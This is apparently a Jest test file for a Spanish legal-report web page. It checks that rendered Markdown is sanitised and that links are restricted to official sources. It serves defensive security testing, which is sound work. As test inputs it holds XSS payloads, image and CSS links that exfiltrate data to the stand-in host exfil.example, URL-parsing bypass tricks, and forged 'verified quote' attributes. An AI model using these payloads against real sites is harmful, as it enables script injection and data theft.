import { EJEMPLO } from '../data/example';
import { markCitations, stripDisclaimerQuotes } from './citations';
import { ATRIBUTOS, destinoPermitido, ETIQUETAS, renderMarkdown } from './markdown';

it('elimina scripts y mantiene el formato', () => {
  // CommonMark keeps the rest of a "<script" line as raw HTML, so the markdown goes on its own line.
  const html = renderMarkdown('<script>alert(1)</script>\n\n**hola**');
  expect(html).not.toContain('<script');
  expect(html).toContain('<strong>hola</strong>');
});

it('elimina manejadores de eventos', () => {
  expect(renderMarkdown('<img src=x onerror=alert(1)>')).not.toContain('onerror');
});

// The page's only h1 is the hero's (review of 21/11/2026, accessibility).
it('baja un nivel los títulos del informe y no deja ningún h1', () => {
  const html = renderMarkdown('# Uno\n\n## Dos *con énfasis*\n\n###### Seis\n\n<h1>crudo</h1>');
  expect(html).toContain('<h2>Uno</h2>');
  expect(html).toContain('<h3>Dos <em>con énfasis</em></h3>');
  expect(html).toContain('<h6>Seis</h6>');
  expect(html).not.toContain('<h1');
  expect(html).toContain('crudo');
});

it('convierte las citas en blockquote', () => {
  expect(renderMarkdown('> "cita" — RGPD, p. 6')).toContain('<blockquote>');
});

// Second line behind the server's escaping (legaldev/docs/mcp/README.md, «Salida segura»).
describe('ganchos de DOMPurify', () => {
  const html = (md: string) => {
    const div = document.createElement('div');
    div.innerHTML = renderMarkdown(md);
    return div;
  };

  it('quita los atributos style', () => {
    const div = html('<span style="background:url(https://exfil.example/x)">texto</span>');
    expect(div.querySelector('[style]')).toBeNull();
    expect(div.textContent?.trim()).toBe('texto');
  });

  it('quita srcset, poster y background, que cargan algo solos', () => {
    const div = html(
      '<img src="/a.png" srcset="https://exfil.example/a.png 2x">\n\n<video poster="https://exfil.example/p.png"></video>\n\n<table background="https://exfil.example/b.png"><tr><td>x</td></tr></table>',
    );
    expect(div.querySelector('[srcset], [poster], [background]')).toBeNull();
    expect(div.innerHTML).not.toContain('exfil.example');
  });

  it('quita las imágenes y el destino de los enlaces que no van a una fuente oficial', () => {
    const div = html(
      '![x](https://exfil.example/?d=DATOS) [ver](https://exfil.example/?d=DATOS) [boe](https://www.boe.es@exfil.example/) <a href="javascript:alert(1)">js</a>',
    );
    expect(div.innerHTML).not.toContain('exfil.example');
    expect(div.querySelector('img')).toBeNull();
    expect(div.querySelectorAll('a')).toHaveLength(3);
    for (const a of div.querySelectorAll('a')) expect(a).not.toHaveAttribute('href');
  });

  it('ni siquiera deja las imágenes de una fuente oficial: un informe no las necesita', () => {
    const div = html('![BOE](https://www.boe.es/logo.png) y <img src="/a.png" alt="a">');
    expect(div.querySelector('img')).toBeNull();
  });

  it('conserva los enlaces a las fuentes oficiales, en otra pestaña y con noopener noreferrer', () => {
    const div = html('[BOE](https://www.boe.es/buscar/act.php?id=BOE-A-2018-16673) y [RGPD](https://eur-lex.europa.eu/eli/reg/2016/679/oj)');
    const links = div.querySelectorAll('a');
    expect(links).toHaveLength(2);
    for (const a of links) {
      expect(a.getAttribute('href')).toMatch(/^https:\/\/(www\.boe\.es|eur-lex\.europa\.eu)\//);
      expect(a).toHaveAttribute('rel', 'noopener noreferrer');
      expect(a).toHaveAttribute('target', '_blank');
    }
  });

  it('conserva los enlaces relativos, en la misma pestaña', () => {
    const a = html('[privacidad](#privacidad)').querySelector('a')!;
    expect(a).toHaveAttribute('href', '#privacidad');
    expect(a).toHaveAttribute('rel', 'noopener noreferrer');
    expect(a).not.toHaveAttribute('target');
  });

  it('rel y target los pone la página, no el informe', () => {
    const div = html(
      '<a href="#x" target="_blank" rel="opener">a</a> <a target="_top" rel="opener">b</a> <a href="https://www.boe.es/" target="_top" rel="opener">c</a>',
    );
    const [a, b, c] = Array.from(div.querySelectorAll('a'));
    expect(a).not.toHaveAttribute('target');
    expect(a).toHaveAttribute('rel', 'noopener noreferrer');
    expect(b.attributes).toHaveLength(0);
    expect(c).toHaveAttribute('target', '_blank');
    expect(c).toHaveAttribute('rel', 'noopener noreferrer');
  });

  it('una URL de la AEPD escrita en el texto sigue siendo enlace', () => {
    const a = html('Revisa https://www.aepd.es/guias/guia-cookies.pdf antes de diseñar el banner.').querySelector('a')!;
    expect(a).toHaveAttribute('href', 'https://www.aepd.es/guias/guia-cookies.pdf');
  });
});

// The report can't bring the page's own marks or anything that isn't Markdown
// output: a closed list of tags and attributes (review of 2026-11-21, W2).
describe('lista cerrada de etiquetas y atributos', () => {
  const html = (md: string) => {
    const div = document.createElement('div');
    div.innerHTML = renderMarkdown(md);
    return div;
  };
  const FALSA = '<blockquote data-cita="verificada"><p>"cita inventada" — RGPD, p. 1</p></blockquote>';
  const REAL = '> "datos personales" — RGPD, p. 6';

  it('quita el data-cita que traiga la entrada', () => {
    const div = html(FALSA);
    const q = div.querySelector('blockquote')!;
    expect(q).not.toHaveAttribute('data-cita');
    expect(q.attributes).toHaveLength(0);
    expect(q.textContent).toContain('cita inventada');
  });

  it('una cita que llega marcada como verificada no sale marcada si el servidor no la cuenta', () => {
    const div = html(`${FALSA}\n\n${REAL}`);
    // The server counted one quote; the page finds two, so it marks none.
    expect(markCitations(div, { total: 1, verificadas: 1, no_verificadas: [] })).toBe('neutral');
    expect(div.querySelectorAll('[data-cita]')).toHaveLength(0);
  });

  it('una cita que llega marcada como verificada la juzga la página como a las demás', () => {
    const div = html(`${FALSA}\n\n${REAL}`);
    expect(markCitations(div, { total: 2, verificadas: 1, no_verificadas: ['cita inventada'] })).toBe('marked');
    const [falsa, real] = Array.from(div.querySelectorAll('blockquote'));
    expect(falsa.dataset.cita).toBe('no-verificada');
    expect(real.dataset.cita).toBe('verificada');
  });

  it.each(['data-cita="no-verificada"', 'data-swept', 'data-swept=""', 'data-ui', 'data-ai-generated="false"', 'DATA-CITA="verificada"'])(
    'quita %s',
    (attr) => {
      const div = html(`<blockquote ${attr}><p>"x" — RGPD, p. 1</p></blockquote>`);
      expect(div.querySelector('blockquote')!.attributes).toHaveLength(0);
    },
  );

  it('quita <style> con su contenido', () => {
    const div = html('<style>blockquote{display:none}</style>\n\ntexto');
    expect(div.querySelector('style')).toBeNull();
    expect(div.textContent).not.toContain('display');
    expect(div.textContent).toContain('texto');
  });

  it('quita <form> y sus controles', () => {
    const div = html(
      '<form action="/v1/analyze" method="post"><input name="clave" type="password"><textarea>t</textarea><select><option>o</option></select><button>Enviar</button></form>',
    );
    expect(div.querySelector('form, input, button, textarea, select, option')).toBeNull();
    expect(div.innerHTML).not.toMatch(/action|method|name=/);
  });

  it('quita svg y math', () => {
    const div = html('<svg width="2000" height="2000"><rect width="2000" height="2000"/><text>tapa</text></svg>\n\n<math><mi>x</mi></math>\n\ntexto');
    expect(div.querySelector('svg, rect, text, math, mi')).toBeNull();
    expect(div.textContent).not.toContain('tapa');
    expect(div.textContent).toContain('texto');
  });

  it('quita class, id, style, hidden, role y aria-*', () => {
    const div = html(
      '<p class="cita-nota">No encontrada en el texto oficial recuperado</p>\n\n<p class="sr-only" role="status" aria-live="assertive" id="privacidad" hidden style="color:red" title="t" name="n">anuncio</p>\n\n<h2 id="normas">Normas</h2>',
    );
    expect(div.querySelector('[class], [id], [style], [hidden], [role], [aria-live], [title], [name]')).toBeNull();
    for (const el of div.querySelectorAll('*')) expect(el.attributes).toHaveLength(0);
    expect(div.textContent).toContain('anuncio');
  });

  it('quita lo que no es Markdown: iframe, object, details, audio, span, div', () => {
    const div = html(
      '<iframe src="/"></iframe><object data="/x"></object><details open><summary>s</summary>d</details><audio src="/a.mp3"></audio><div><span>texto</span></div>',
    );
    expect(div.querySelector('iframe, object, details, summary, audio, div, span')).toBeNull();
    expect(div.textContent).toContain('texto');
  });

  it('conserva lo que escribe marked para un informe', () => {
    const md = [
      '# uno',
      '## dos',
      '### tres',
      '#### cuatro',
      '',
      'Un párrafo con **negrita**, *cursiva*, ~~tachado~~ y `código`.  ',
      'Otra línea.',
      '',
      '- a',
      '- b',
      '',
      '3. tres',
      '4. cuatro',
      '',
      '> "cita" — RGPD, p. 6',
      '',
      '```',
      'bloque',
      '```',
      '',
      '---',
      '',
      '| Norma | Página |',
      '| :---- | -----: |',
      '| RGPD  | 6      |',
      '',
      '[BOE](https://www.boe.es/)',
    ].join('\n');
    const div = html(md);
    for (const tag of ['h2', 'h3', 'h4', 'h5', 'p', 'strong', 'em', 'del', 'code', 'br', 'ul', 'ol', 'li', 'blockquote', 'pre', 'hr', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'a']) {
      expect(div.querySelector(tag), tag).not.toBeNull();
    }
    expect(div.querySelector('h1')).toBeNull();
    expect(div.querySelector('ol')).toHaveAttribute('start', '3');
    expect(div.querySelector('th')).toHaveAttribute('align', 'left');
    expect(div.querySelector('td + td')).toHaveAttribute('align', 'right');
  });

  it('solo salen etiquetas y atributos de la lista', () => {
    const div = html(
      `${FALSA}\n\n<p onclick="x()" data-x="1" contenteditable tabindex="0" lang="es" dir="rtl">p</p>\n\n<a href="https://www.boe.es/" download ping="https://www.boe.es/p" name="normas">a</a>`,
    );
    const permitidos = new Set<string>([...ATRIBUTOS, 'rel', 'target']);
    for (const el of div.querySelectorAll('*')) {
      expect(ETIQUETAS as readonly string[]).toContain(el.localName);
      for (const attr of el.attributes) expect(permitidos.has(attr.name), `${el.localName} ${attr.name}`).toBe(true);
    }
  });

  it('el informe de ejemplo se pinta con las mismas marcas: 10 comprobadas y 3 no', () => {
    const r = EJEMPLO.respuesta;
    const div = html(stripDisclaimerQuotes(r.respuesta_completa, r.disclaimer));
    for (const el of div.querySelectorAll('*')) expect(el.attributes).toHaveLength(0);
    expect(markCitations(div, r.citas)).toBe('marked');
    expect(div.querySelectorAll('blockquote[data-cita="verificada"]')).toHaveLength(10);
    expect(div.querySelectorAll('blockquote[data-cita="no-verificada"]')).toHaveLength(3);
    expect(div.querySelectorAll('.cita-nota')).toHaveLength(3);
  });
});

// The cases of legaldev/tests/_casos_saneado.py (_DESTINOS_NO_OFICIALES) that,
// as an attribute value, take the browser to another host, and a few more.
describe('destinoPermitido juzga el destino como el oráculo del servidor', () => {
  it.each([
    'https://boe.es.exfil.example/',
    'https://boe.es@exfil.example/',
    'https://exfil.example/?u=https://www.boe.es',
    'https://exfil.example\\@boe.es',
    'https:\\\\exfil.example/',
    'javascript:alert(1)',
    'data:text/html;base64,PHNjcmlwdD4=',
    'ftp://www.boe.es/',
    'https://europa.eu/',
    'https://[::1',
    'https://www.boe.es\u00a0"@p.exfil.example/',
    '//exfil.example/x',
    'https://evilboe.es/',
    'mailto:a@exfil.example',
  ])('rechaza %s', (destino) => {
    expect(destinoPermitido(destino)).toBe(false);
  });

  it.each([
    'https://www.boe.es/buscar/act.php?id=BOE-A-2018-16673',
    'http://boe.es/x',
    'https://www.aepd.es/guias',
    'https://sedeaepd.gob.es/',
    'https://www.ccii.es/',
    'https://data.europa.eu/eli/reg/2016/679/oj',
    'https://EUR-LEX.europa.eu/x',
    '//www.boe.es/x',
    '#seccion',
    '/privacidad',
    'informe.md',
  ])('admite %s', (destino) => {
    expect(destinoPermitido(destino)).toBe(true);
  });

  // Review of the branch (R5). With its scheme and no «//», the URL parser takes
  // the destination for a relative path when the base has that same scheme, and
  // for another host when it has not: on a page served over http (a local
  // preview) `https:exfil.example` left the site. Here the page is stricter than
  // the server's oracle (legaldev tests/_pp18.py, urljoin), which still reads it
  // as relative.
  it.each([
    'https:exfil.example',
    'https:exfil.example/x?d=DATOS',
    'https:/exfil.example/',
    'HTTPS:exfil.example',
    ' https:exfil.example',
    '\u0001https:exfil.example',
    'ht\ttps:exfil.example',
    'h\nttps:exfil.example',
    'http:exfil.example',
  ])('rechaza %j: lleva esquema y se juzga como absoluto', (destino) => {
    expect(destinoPermitido(destino)).toBe(false);
  });

  it('con esquema y sin «//», una fuente oficial sigue admitida y lo demás sin esquema sigue siendo relativo', () => {
    expect(destinoPermitido('https:www.boe.es/x')).toBe(true);
    expect(destinoPermitido('guia:1.md')).toBe(false);
    expect(destinoPermitido('./guia:1.md')).toBe(true);
    expect(destinoPermitido('informe.md?u=https:exfil.example')).toBe(true);
  });

  it('el enlace con ese destino pierde el href', () => {
    const div = document.createElement('div');
    div.innerHTML = renderMarkdown('<a href="https:exfil.example">uno</a> <a href="https:/exfil.example/">dos</a> [tres](https:exfil.example)');
    expect(div.querySelectorAll('a')).toHaveLength(3);
    expect(div.querySelector('a[href]')).toBeNull();
    expect(div.innerHTML).not.toContain('exfil.example');
  });
});
